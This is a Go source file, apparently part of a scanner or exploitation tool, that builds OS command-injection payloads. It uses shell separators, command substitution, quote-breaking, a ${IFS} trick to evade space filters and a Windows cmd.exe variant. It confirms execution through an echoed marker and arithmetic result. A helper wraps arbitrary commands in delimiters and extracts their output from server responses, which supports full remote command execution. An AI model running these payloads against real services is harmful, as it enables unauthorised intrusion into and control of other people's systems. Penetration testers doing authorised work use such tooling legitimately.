package main

import (
	"fmt"
	"math/rand"
	"strings"
)

type payload struct {
	Nome  string
	Valor string
	Prova string
	Nota  string

	Molde string
}

type provaRCE struct {
	Marcador string
	Esperado string
}

func novaProvaRCE() provaRCE {
	const letras = "abcdefghijklmnopqrstuvwxyz0123456789"
	b := make([]byte, 8)
	for i := range b {
		b[i] = letras[rand.Intn(len(letras))]
	}
	m := "z" + string(b)
	return provaRCE{Marcador: m, Esperado: m + "481"}
}

func payloadsRCE(p provaRCE) []payload {
	cmd := "echo " + p.Marcador + "$((13*37))"
	var out []payload
	forma := []struct{ nome, molde string }{
		{"ponto e vírgula", ";%s"},
		{"pipe", "|%s"},
		{"E comercial duplo", "&&%s"},
		{"OU duplo", "||%s"},
		{"substituição $()", "$(%s)"},
		{"crase", "`%s`"},
		{"nova linha", "%%0a%s"},
		{"aspas simples fechadas + ;", "';%s;'"},
		{"aspas duplas fechadas + ;", "\";%s;\""},
		{"aspas duplas + substituição", "\"$(%s)\""},
		{"windows &", "&%s"},
	}
	for _, f := range forma {
		out = append(out, payload{
			Nome:  "injeção de comando por " + f.nome,
			Valor: fmt.Sprintf(f.molde, cmd),
			Prova: p.Esperado,
			Nota:  "a resposta traz o RESULTADO de 13*37 — a conta só existe se um shell a avaliou",
			Molde: f.molde,
		})
	}
	cmdIFS := "echo${IFS}" + p.Marcador + "$((13*37))"
	for _, f := range []struct{ nome, molde string }{
		{"ponto e vírgula", ";%s"},
		{"substituição $()", "$(%s)"},
		{"crase", "`%s`"},
	} {
		out = append(out, payload{
			Nome:  "injeção de comando por " + f.nome + " (sem espaço, ${IFS})",
			Valor: fmt.Sprintf(f.molde, cmdIFS),
			Prova: p.Esperado,
			Nota:  "espaço trocado por ${IFS}: passa por filtro que barra espaço, e a conta 13*37 ainda prova o shell",
			Molde: f.molde,
		})
	}
	out = append(out, payload{
		Nome:  "injeção de comando (Windows, %CD%)",
		Valor: "&echo " + p.Marcador + "%CD%",
		Prova: p.Marcador + ":\\",
		Nota:  "o %CD% expandido prova execução no cmd.exe",
		Molde: "&%s",
	})
	return out
}

func comandoDelimitado(p provaRCE, cmd string) (payloadCmd string, ini, fim string) {
	ini, fim = p.Marcador+"INI", p.Marcador+"FIM"
	return fmt.Sprintf("echo %s; %s; echo %s", ini, cmd, fim), ini, fim
}

func recortar(corpo, ini, fim string) (string, bool) {
	i := strings.Index(corpo, ini)
	if i < 0 {
		return "", false
	}
	resto := corpo[i+len(ini):]
	j := strings.Index(resto, fim)
	if j < 0 {
		return strings.TrimSpace(resto), true
	}
	return strings.TrimSpace(resto[:j]), true
}

type veredito struct {
	Confirmado bool
	Evidencia  string
}

func avaliar(p payload, corpo string) veredito {
	if p.Prova != "" && strings.Contains(corpo, p.Prova) {
		return veredito{Confirmado: true, Evidencia: trechoAoRedor(corpo, p.Prova)}
	}
	return veredito{}
}

func trechoAoRedor(corpo, alvo string) string {
	i := strings.Index(corpo, alvo)
	if i < 0 {
		return ""
	}
	ini := i - 60
	if ini < 0 {
		ini = 0
	}
	fim := i + len(alvo) + 60
	if fim > len(corpo) {
		fim = len(corpo)
	}
	return strings.TrimSpace(strings.ReplaceAll(corpo[ini:fim], "\n", " "))
}

func primeirasLinhas(s string, n int) string {
	linhas := strings.SplitN(s, "\n", n+1)
	if len(linhas) > n {
		linhas = linhas[:n]
	}
	return strings.Join(linhas, "\n")
}
